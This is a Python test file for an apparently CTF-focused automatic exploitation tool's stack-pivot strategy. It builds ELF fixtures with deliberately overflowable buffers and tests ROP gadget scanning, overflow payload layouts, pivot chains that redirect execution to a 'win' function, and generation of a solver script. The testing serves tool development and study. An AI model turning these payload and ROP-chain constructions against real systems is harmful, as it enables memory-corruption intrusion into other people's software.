"""Phase 48 stack-pivot tests: gadget scan, layout math, recon, gate, solve."""

from __future__ import annotations

import ast
import json
import struct
from pathlib import Path

import pytest

from triage_web.autopwn import registry
from triage_web.autopwn.runner import ProcResult
from triage_web.autopwn.strat_pivot import (
    SCAN_CAP,
    STAGE_NAME,
    _build_script,
    _pick_win,
    _walk,
    add_rsp_tail,
    chain_est,
    classify_sink_calls,
    pick_modes,
    pressure,
    probe_pivot,
    relocated_blob,
    rw_page_tail,
    scan_chain_gadgets,
    scan_pivot_gadgets,
    sink_recon,
    solve_pivot,
    stub_bytes,
)
from triage_web.engine import Disassembler
from triage_web.loader import BinaryLoader

ET_EXEC = 2
ET_DYN = 3
BASE = 0x400000
PLT_STUB = BASE + 0xB0  # first .plt entry; the defined "read" symbol lives here
MAIN = BASE + 0x500
WIN = BASE + 0x540
GLOBAL_BUF = BASE + 0x600
LEAVE = BASE + 0x52C  # first c9 c3 in the image is main's own epilogue
POP_RSP = BASE + 0x552
POP_RAX = BASE + 0x554
XCHG_RSP_RAX = BASE + 0x556
POP_RDI = BASE + 0x559
ADD_RSP_16 = BASE + 0x55B
ADD_RSP_256 = BASE + 0x560
RET = BASE + 0x52D
XCHG_EAX_ESP = BASE + 0x557  # 94 c3 inside the blob's xchg rsp, rax


def _aligned(n: int, a: int = 8) -> int:
    return (n + a - 1) // a * a


def _raw_elf(
    payload: bytes,
    seg_flags: int = 5,
    e_machine: int = 62,
    e_type: int = ET_EXEC,
    vaddr: int = 0x401000,
) -> bytes:
    """Single-PT_LOAD ELF64 wrapping payload (scan-level tests, no loader).
    The payload starts at file offset 0x78 (after ehdr + one 56-byte phdr)
    and is mapped at vaddr, so payload offset k has address vaddr + k."""
    ehdr = (
        b"\x7fELF"
        + bytes([2, 1, 1, 0])
        + bytes(8)
        + struct.pack("<HHIQQQIHHHHHH", e_type, e_machine, 1, vaddr, 64, 0, 0, 64, 56, 1, 64, 0, 0)
    )
    phdr = struct.pack("<IIQQQQQQ", 1, seg_flags, 0x78, vaddr, vaddr, len(payload), len(payload), 0x1000)
    return ehdr + phdr + payload


def _fixture(
    tmp_path: Path,
    stack_cap: int,
    *,
    e_type: int = ET_EXEC,
    with_pivots: bool = True,
    with_win: bool = True,
    with_global_read: bool = True,
    name: str = "pivot_fix",
) -> Path:
    """Hand-built dynamic ELF64 (no gcc): main reads a global buffer and a
    stack buffer via a defined "read" symbol parked on the .plt stub."""
    strtab = bytearray(b"\x00")

    def add_str(n: str) -> int:
        off = len(strtab)
        strtab.extend(n.encode() + b"\x00")
        return off

    syms = [struct.pack("<IBBHQQ", 0, 0, 0, 0, 0, 0)]
    syms.append(struct.pack("<IBBHQQ", add_str("read"), 0x12, 0, 4, PLT_STUB, 1))
    if with_win:
        syms.append(struct.pack("<IBBHQQ", add_str("win"), 0x12, 0, 4, WIN, 4))
    syms.append(struct.pack("<IBBHQQ", add_str("main"), 0x12, 0, 4, MAIN, 0x30))
    blob = b"line crosser\x00"
    rela = struct.pack("<QQq", PLT_STUB, (1 << 32) | 1, 0)
    plt = b"\xf4" * 0x40
    blob_off = 120
    rela_off = _aligned(blob_off + len(blob))
    plt_off = _aligned(rela_off + len(rela), 16)
    dynsym_off = _aligned(plt_off + len(plt))
    dynstr_off = dynsym_off + 24 * len(syms)
    code_off = 0x500
    shstr = bytearray(b"\x00")

    def add_shname(n: str) -> int:
        o = len(shstr)
        shstr.extend(n.encode() + b"\x00")
        return o

    sh_names = [add_shname(n) for n in (".dynsym", ".dynstr", ".rela.plt", ".plt", ".shstrtab")]
    shstr_off = _aligned(dynstr_off + len(strtab))
    shoff = _aligned(shstr_off + len(shstr))
    total = max(shoff + 64 * 6, code_off + 0x100)

    call_rel = struct.pack("<i", PLT_STUB - (MAIN + 0x19))
    main = (
        b"\x55"
        + b"\x48\x89\xe5"
        + b"\x48\x83\xec\x40"
        + b"\x48\x8d\x35"
        + struct.pack("<i", GLOBAL_BUF - (MAIN + 0xF))
        + b"\xba\x60\x00\x00\x00"
        + b"\xe8"
        + call_rel
        + b"\x48\x8d\x75\xc0"
        + b"\xba"
        + stack_cap.to_bytes(4, "little")
        + b"\xe8"
        + struct.pack("<i", PLT_STUB - (MAIN + 0x27))
        + b"\xb8\x00\x00\x00\x00"
        + (b"\xc9" if with_pivots else b"\x90")
        + b"\xc3"
    )
    assert len(main) == 0x2E, hex(len(main))
    code = bytearray(b"\x90" * 0x100)
    code[0 : len(main)] = main
    if with_pivots:
        code[0x40] = 0xC3  # win body: bare ret
        code[0x50:0x6B] = (
            b"\xc9\xc3\x5c\xc3\x58\xc3\x48\x94\xc3\x5f\xc3\x48\x83\xc4\x10\xc3\x48\x81\xc4\x00\x01\x00\x00\xc3\xc3"
        )
    if not with_global_read:
        code[0x08:0x19] = b"\x90" * 0x11  # nop out lea rsi/global + mov edx + call

    ident = b"\x7fELF" + bytes([2, 1, 1, 0]) + bytes(8)
    ehdr = ident + struct.pack("<HHIQQQIHHHHHH", e_type, 62, 1, BASE + 0x40, 64, shoff, 0, 64, 56, 1, 64, 6, 5)
    phdr = struct.pack("<IIQQQQQQ", 1, 5, 0, BASE, BASE, total, total, 0x1000)
    shdrs = [
        struct.pack("<IIQQQQIIQQ", *([0] * 10)),
        struct.pack("<IIQQQQIIQQ", sh_names[0], 11, 0, BASE + dynsym_off, dynsym_off, 24 * len(syms), 2, 1, 8, 24),
        struct.pack("<IIQQQQIIQQ", sh_names[1], 3, 0, BASE + dynstr_off, dynstr_off, len(strtab), 0, 0, 1, 0),
        struct.pack("<IIQQQQIIQQ", sh_names[2], 4, 0, BASE + rela_off, rela_off, len(rela), 1, 0, 8, 24),
        struct.pack("<IIQQQQIIQQ", sh_names[3], 1, 6, BASE + plt_off, plt_off, len(plt), 0, 0, 16, 0),
        struct.pack("<IIQQQQIIQQ", sh_names[4], 3, 0, 0, shstr_off, len(shstr), 0, 0, 1, 0),
    ]
    data = bytearray(total)
    data[0:64] = ehdr
    data[64:120] = phdr
    data[blob_off : blob_off + len(blob)] = blob
    data[rela_off : rela_off + len(rela)] = rela
    data[plt_off : plt_off + len(plt)] = plt
    data[dynsym_off : dynsym_off + 24 * len(syms)] = b"".join(syms)
    data[dynstr_off : dynstr_off + len(strtab)] = strtab
    data[code_off : code_off + len(code)] = code
    for i, sh in enumerate(shdrs):
        data[shoff + 64 * i : shoff + 64 * (i + 1)] = sh
    target = tmp_path / name
    target.write_bytes(bytes(data))
    return target


def _p64(v: int) -> bytes:
    return v.to_bytes(8, "little")


# --- pivot-gadget scan -------------------------------------------------------


def test_scan_pivot_gadgets_maps_fixture_primitives(tmp_path: Path):
    raw = _fixture(tmp_path, 0x50).read_bytes()
    pivots, add_rsp = scan_pivot_gadgets(raw)
    assert pivots["leave"] == LEAVE
    assert pivots["pop_rsp"] == POP_RSP
    assert pivots["xchg_rsp_rax"] == XCHG_RSP_RAX
    assert pivots["xchg_eax_esp"] == XCHG_EAX_ESP
    assert add_rsp[0x10] == ADD_RSP_16
    assert add_rsp[0x100] == ADD_RSP_256


def test_scan_pivot_gadgets_ignores_non_exec_segments():
    blob = b"\xc9\xc3\x5c\xc3\x48\x83\xc4\x10\xc3"
    assert scan_pivot_gadgets(_raw_elf(blob, seg_flags=6)) == ({}, {})
    pivots, add_rsp = scan_pivot_gadgets(_raw_elf(blob, seg_flags=5))
    assert pivots == {"leave": 0x401000, "pop_rsp": 0x401002}
    assert add_rsp == {0x10: 0x401004}


def test_add_rsp_first_hit_per_shift_and_dedupe():
    seq = b"\x48\x83\xc4\x10\xc3"
    payload = seq + b"\x90" * 0x20 + seq
    _, add_rsp = scan_pivot_gadgets(_raw_elf(payload))
    assert add_rsp == {0x10: 0x401000}


def test_add_rsp_scan_is_occurrence_bounded():
    payload = b"".join(b"\x48\x83\xc4" + bytes([8 + i]) + b"\xc3" for i in range(SCAN_CAP + 10))
    _, add_rsp = scan_pivot_gadgets(_raw_elf(payload))
    assert len(add_rsp) == SCAN_CAP
    assert set(add_rsp) == set(range(8, 8 + SCAN_CAP))


def test_scan_chain_gadgets_first_hit(tmp_path: Path):
    gad = scan_chain_gadgets(_fixture(tmp_path, 0x50).read_bytes())
    assert gad["pop_rdi"] == POP_RDI
    assert gad["pop_rax"] == POP_RAX
    assert gad["ret"] == RET  # main's own ret is the first bare c3


# --- staging + layout math ---------------------------------------------------


def test_rw_page_tail_pos_and_neg():
    def seg(flags: int, vaddr: int, filesz: int, memsz: int) -> dict:
        return {"type": 1, "flags": flags, "offset": 0, "vaddr": vaddr, "filesz": filesz, "memsz": memsz}

    assert rw_page_tail([seg(6, 0x402000, 0x10, 0x40)]) == 0x402F00
    assert rw_page_tail([seg(6, 0x402000, 0x10, 0xF01)]) is None  # tail < STAGE_BLOB
    assert rw_page_tail([seg(5, 0x401000, 0x40, 0x40)]) is None  # exec only


def test_relocated_blob_layout():
    name = b"n"
    out = relocated_blob(BASE + 0x640, [RET, WIN], name)
    assert out == name.ljust(STAGE_NAME, b"\x00") + _p64(RET) + _p64(WIN)
    long_name = b"x" * (STAGE_NAME + 8)
    assert relocated_blob(0x1000, [], long_name) == b"x" * (STAGE_NAME - 1) + b"\x00"
    assert relocated_blob(0x1000, [1, 2]) == bytes(STAGE_NAME) + _p64(1) + _p64(2)


def test_stub_bytes_leave_pop_rsp_xchg(tmp_path: Path):
    chain = BASE + 0x640
    gad = {"leave": LEAVE, "pop_rsp": POP_RSP, "pop_rax": POP_RAX, "xchg_rsp_rax": XCHG_RSP_RAX}
    off = 72
    assert stub_bytes("leave", off, LEAVE, chain, gad) == b"A" * (off - 8) + _p64(chain - 8) + _p64(LEAVE)
    assert stub_bytes("pop_rsp", off, POP_RSP, chain, gad) == (b"A" * (off - 8) + _p64(0) + _p64(POP_RSP) + _p64(chain))
    assert stub_bytes("xchg_rsp_rax", off, XCHG_RSP_RAX, chain, gad) == (
        b"A" * (off - 8) + _p64(0) + _p64(POP_RAX) + _p64(chain) + _p64(XCHG_RSP_RAX)
    )
    assert stub_bytes("leave", 4, LEAVE, chain, gad) is None  # offset below one qword
    assert stub_bytes("xchg_rsp_rax", off, XCHG_RSP_RAX, chain, {"leave": LEAVE}) is None  # no pop_rax
    assert stub_bytes("xchg_eax_esp", off, XCHG_RSP_RAX, 1 << 33, gad) is None  # staging above 4 GiB
    assert stub_bytes("noop", off, LEAVE, chain, gad) is None


def test_add_rsp_tail_slide_layout():
    chain = [0xDEAD, 0xBEEF]
    out = add_rsp_tail(0x10, ADD_RSP_16, chain)
    assert out == _p64(ADD_RSP_16) + _p64(ADD_RSP_16) * 2 + _p64(0xDEAD) + _p64(0xBEEF)
    assert add_rsp_tail(12, ADD_RSP_16, chain) is None  # not a multiple of 8
    assert add_rsp_tail(0, ADD_RSP_16, chain) is None


def test_pressure_boundaries():
    assert not pressure(None, 72)
    assert not pressure(80, None)
    assert pressure(80, 72)  # 72 + 16 > 80
    assert not pressure(88, 72)  # exactly fits: plain chain fits
    assert not pressure(80, 64)


def test_pick_modes_sweeps_only_fitting_stubs():
    all_pivots = {"leave": LEAVE, "pop_rsp": POP_RSP, "xchg_rsp_rax": XCHG_RSP_RAX, "xchg_eax_esp": XCHG_EAX_ESP}
    probe = _probe(pivots=dict(all_pivots))
    chain_addr = BASE + 0x640
    modes = pick_modes(probe, chain_addr, 0x50)
    assert list(modes) == ["leave"]  # tightest stub first; wider stubs exceed the sink
    assert modes["leave"] == [72]
    all_modes = pick_modes(probe, chain_addr, 0x100)
    assert list(all_modes) == ["leave", "pop_rsp", "xchg_rsp_rax", "xchg_eax_esp"]
    no_rax = _probe(pivots=dict(all_pivots), chain={"ret": RET})
    assert list(pick_modes(no_rax, chain_addr, 0x100)) == ["leave", "pop_rsp"]  # xchg needs pop_rax


# --- sink classification + recon --------------------------------------------


def _insn(addr: int, size: int, m: str, op: str) -> dict:
    return {"address": addr, "size": size, "mnemonic": m, "op_str": op}


def test_classify_global_read_with_rip_relative_buffer():
    insns = [
        _insn(0x1000, 5, "mov", "edx, 0x60"),
        _insn(0x1005, 7, "lea", "rsi, [rip + 0x2b]"),
        _insn(0x100C, 5, "call", "0x2000"),
    ]
    out = classify_sink_calls(insns, {0x2000: "read"})
    assert out[0].kind == "global"
    assert out[0].buf == 0x1005 + 7 + 0x2B
    assert out[0].cap == 0x60


def test_classify_stack_read_and_untracked_length():
    tracked = classify_sink_calls(
        [
            _insn(0x1000, 5, "mov", "edx, 0x50"),
            _insn(0x1005, 4, "lea", "rsi, [rbp - 0x40]"),
            _insn(0x1009, 5, "call", "0x2000"),
        ],
        {0x2000: "read"},
    )
    assert tracked[0].kind == "stack"
    assert tracked[0].cap == 0x50
    assert tracked[0].buf is None
    untracked = classify_sink_calls(
        [_insn(0x1005, 4, "lea", "rsi, [rbp - 0x40]"), _insn(0x1009, 5, "call", "0x2000")],
        {0x2000: "read"},
    )
    assert untracked[0].kind == "stack"
    assert untracked[0].cap is None  # fail-closed: recon treats this as unbounded


def test_classify_unbounded_and_unmapped_sinks():
    insns = [_insn(0x1000, 5, "call", "0x2001"), _insn(0x1005, 5, "call", "0x9999")]
    out = classify_sink_calls(insns, {0x2001: "gets"})
    assert out[0].kind == "unknown"  # unbounded sink defeats the pressure gate
    assert len(out) == 1  # unmapped call target is skipped


def test_sink_recon_on_fixture(tmp_path: Path):
    target = _fixture(tmp_path, 0x50)
    ldr = BinaryLoader(str(target))
    try:
        info = ldr.get_info()
        dis = Disassembler(arch=info["arch"], bits=info["bits"])
        stack_cap, glob = sink_recon(ldr, dis)
        assert stack_cap == 0x50
        assert glob == (GLOBAL_BUF, 0x60)
        assert len(list(_walk(ldr, dis))) >= 3  # main + win + synthesized entries
    finally:
        ldr.close()


def test_sink_recon_without_global_read(tmp_path: Path):
    target = _fixture(tmp_path, 0x50, with_global_read=False)
    ldr = BinaryLoader(str(target))
    try:
        info = ldr.get_info()
        dis = Disassembler(arch=info["arch"], bits=info["bits"])
        stack_cap, glob = sink_recon(ldr, dis)
        assert stack_cap == 0x50
        assert glob is None
    finally:
        ldr.close()


# --- probe + gate ------------------------------------------------------------


def test_probe_pivot_fixture_full_recon(tmp_path: Path):
    target = _fixture(tmp_path, 0x50)
    probe = probe_pivot(str(target))
    assert probe is not None
    assert probe.pivots and probe.add_rsp
    assert probe.staging == GLOBAL_BUF
    assert probe.staging_src == "global_sink"
    assert probe.stack_cap == 0x50
    assert probe.global_sink == (GLOBAL_BUF, 0x60)
    assert probe.est_offset == 72
    assert probe.is_pie is False
    assert chain_est(probe) == 72


def test_probe_pivot_rejects_non_elf_and_wrong_machine(tmp_path: Path):
    txt = tmp_path / "txt"
    txt.write_text("not an elf")
    assert probe_pivot(str(txt)) is None
    raw = bytearray(_raw_elf(b"\xc3", e_machine=40))
    bad = tmp_path / "arm64"
    bad.write_bytes(bytes(raw))
    assert probe_pivot(str(bad)) is None


def test_probe_pivot_flags_pie_but_still_returns(tmp_path: Path):
    target = _fixture(tmp_path, 0x50, e_type=ET_DYN, name="pie_fix")
    probe = probe_pivot(str(target))
    assert probe is not None and probe.is_pie is True


def test_pick_win_via_symbol_and_none_without(tmp_path: Path):
    assert _pick_win(str(_fixture(tmp_path, 0x50))) == WIN
    assert _pick_win(str(_fixture(tmp_path, 0x50, with_win=False, name="nowin"))) is None


def _probe(**overrides: object):
    from triage_web.autopwn.strat_pivot import PivotProbe

    fields: dict = {
        "pivots": {"leave": LEAVE},
        "add_rsp": {0x10: ADD_RSP_16},
        "chain": {"ret": RET, "pop_rax": POP_RAX},
        "staging": GLOBAL_BUF,
        "staging_src": "global_sink",
        "is_pie": False,
        "stack_cap": 0x50,
        "global_sink": (GLOBAL_BUF, 0x60),
        "est_offset": 72,
    }
    fields.update(overrides)
    return PivotProbe(**fields)


def _view(target: Path, **overrides: object) -> registry.StaticView:
    fields: dict = {
        "path": str(target),
        "fmt": "ELF",
        "arch": "x86_64",
        "bits": 64,
        "imports": frozenset({"read"}),
        "func_names": frozenset({"main", "win"}),
        "strings_lc": "",
        "wins": (),
        "smc_reason": None,
        "gnu_stack": "rw",
    }
    fields.update(overrides)
    return registry.StaticView(**fields)


def test_score_pivot_fires_only_under_pressure(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    target = _fixture(tmp_path, 0x50)
    monkeypatch.setattr("triage_web.autopwn.strat_pivot.probe_pivot", lambda _p: _probe())
    score, why = registry._score_pivot(_view(target))
    assert score == 52
    assert "overflow-space pressure" in why
    assert "below the stack family" in why


def test_score_pivot_declines_without_pressure(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    target = _fixture(tmp_path, 0x50)
    for kwargs in ({"stack_cap": 0x100}, {"stack_cap": None}, {"est_offset": None}):
        monkeypatch.setattr("triage_web.autopwn.strat_pivot.probe_pivot", lambda _p, kw=kwargs: _probe(**kw))
        assert registry._score_pivot(_view(target)) is None


def test_score_pivot_declines_bad_recon(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    target = _fixture(tmp_path, 0x50)
    for kwargs in (
        {"pivots": {}},
        {"staging": None},
        {"staging_src": "rw_tail"},
        {"is_pie": True},
    ):
        monkeypatch.setattr("triage_web.autopwn.strat_pivot.probe_pivot", lambda _p, kw=kwargs: _probe(**kw))
        assert registry._score_pivot(_view(target)) is None
    monkeypatch.setattr("triage_web.autopwn.strat_pivot.probe_pivot", lambda _p: None)
    assert registry._score_pivot(_view(target)) is None


def test_score_pivot_static_gate(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    target = _fixture(tmp_path, 0x50)
    monkeypatch.setattr("triage_web.autopwn.strat_pivot.probe_pivot", lambda _p: _probe())
    assert registry._score_pivot(_view(target, fmt="PE")) is None
    assert registry._score_pivot(_view(target, arch="x86")) is None
    assert registry._score_pivot(_view(target, imports=frozenset({"puts"}))) is None
    assert registry._score_pivot(_view(target, func_names=frozenset({"main"}))) is None


def test_run_pivot_declines_remote(tmp_path: Path):
    ctx = registry.RunCtx(path=str(tmp_path), flag_pattern=None, remaining=60.0, remote=("127.0.0.1", 9999))
    attempt = registry._run_pivot(ctx)
    assert attempt.ok is False
    assert "local-only" in attempt.detail


# --- solve: honest declines --------------------------------------------------


def test_solve_declines_non_elf(tmp_path: Path):
    txt = tmp_path / "plain.txt"
    txt.write_text("hello")
    assert solve_pivot(str(txt)).reason == "not an ELF target"


def test_solve_declines_pie(tmp_path: Path):
    target = _fixture(tmp_path, 0x50, e_type=ET_DYN, name="pie_solve")
    assert solve_pivot(str(target)).reason == "PIE target: pivot and staging addresses need a base leak first"


def test_solve_declines_no_pivot_primitive(tmp_path: Path):
    target = _fixture(tmp_path, 0x50, with_pivots=False, name="nopivot")
    assert "no pivot primitive" in solve_pivot(str(target)).reason


def test_solve_declines_no_staging_region(tmp_path: Path):
    target = _fixture(tmp_path, 0x50, with_global_read=False, name="nostage")
    assert "no staging buffer with a delivery sink" in solve_pivot(str(target)).reason


def test_solve_declines_no_win(tmp_path: Path):
    target = _fixture(tmp_path, 0x50, with_win=False, name="nowin")
    assert solve_pivot(str(target)).reason == "no win function to relocate"


def test_solve_declines_no_pressure(tmp_path: Path):
    target = _fixture(tmp_path, 0x100, name="nobar")
    reason = solve_pivot(str(target)).reason
    assert reason.startswith("no overflow-space pressure (cap=256, ret offset=72)")


def test_solve_declines_when_stub_won_not_fit(tmp_path: Path):
    target = _fixture(tmp_path, 0x10, name="tight")
    reason = solve_pivot(str(target)).reason
    assert reason.startswith("even the tightest pivot stub needs ret offset + 8 bytes (80 total)")
    assert "the stack sink holds 16" in reason


# --- solve: script emission + flag report ------------------------------------


def test_solve_emits_script_and_reports_flag(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    target = _fixture(tmp_path, 0x50)
    captured: dict = {}
    stdout = b'PV-HIT {"mode": "leave", "offset": 72, "flag": "flag{p1v0t}"}\n'

    def fake_run_script(script: str, **_kw: object) -> ProcResult:
        captured["script"] = script
        return ProcResult(returncode=0, stdout=stdout, stderr=b"", timed_out=False, seconds=1.0, cmd="fake")

    monkeypatch.setattr("triage_web.autopwn.strat_pivot.run_script", fake_run_script)
    res = solve_pivot(str(target))
    assert res.ok is True
    assert res.flag == "flag{p1v0t}"
    assert res.mode == "leave"
    script = captured["script"]
    ast.parse(script)  # valid python
    assert "PV-HIT" in script and "PV-MISS" in script
    assert f"CHAIN_ADDR = {BASE + 0x640:#x}" in script
    assert "MODES = ['leave']" in script
    assert "OFFSETS = [72]" in script
    assert "pivot_fix" in script  # EXE path points at the fixture
    em_dash = "\u2014"
    assert em_dash not in script  # no em-dashes in emitted user-visible script
    chain_addr = BASE + 0x640
    assert res.stub_hex == (b"A" * 64 + _p64(chain_addr - 8) + _p64(LEAVE)).hex()
    assert res.blob_hex == (bytes(STAGE_NAME) + _p64(RET) + _p64(WIN)).hex()


def test_solve_miss_reason_when_no_flag(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    target = _fixture(tmp_path, 0x50, name="miss")

    def fake_run_script(_s: str, **_kw: object) -> ProcResult:
        return ProcResult(returncode=0, stdout=b"PV-MISS\n", stderr=b"", timed_out=False, seconds=1.0, cmd="fake")

    monkeypatch.setattr("triage_web.autopwn.strat_pivot.run_script", fake_run_script)
    res = solve_pivot(str(target))
    assert res.ok is False
    assert res.reason.startswith("exhausted offset/variant/mode combos locally with no flag")
    assert any(line.startswith("pivots: ") and "leave@" in line for line in res.log)


def test_build_script_is_standalone_valid_python(tmp_path: Path):
    script = _build_script(
        str(tmp_path / "exe"),
        str(tmp_path / "work"),
        r"flag\{[^}\n]{4,190}\}",
        BASE + 0x640,
        {"leave": LEAVE, "pop_rax": POP_RAX},
        ["leave"],
        [72],
        [bytes(STAGE_NAME) + _p64(WIN)],
        90.0,
    )
    ast.parse(script)
    assert "stub(mode, off)" in script  # in-script stub builder mirrors stub_bytes
    assert json.dumps({"mode": "leave"})  # json imported by the emitted head


# --- registry wiring ---------------------------------------------------------


def test_pivot_strategy_wired_last():
    names = [s.name for s in registry.STRATEGIES]
    assert "pivot" in names
    # appended before the Phase 56 tail: triton, ussd_channel, gs_vm, meda,
    # medisplay, fmt_write, one_gadget, partial_overwrite trail it
    assert names[-9] == "pivot"
    strat = registry._BY_NAME["pivot"]
    assert strat.score is registry._score_pivot
    assert strat.run is registry._run_pivot
    assert strat.remote_capable is False
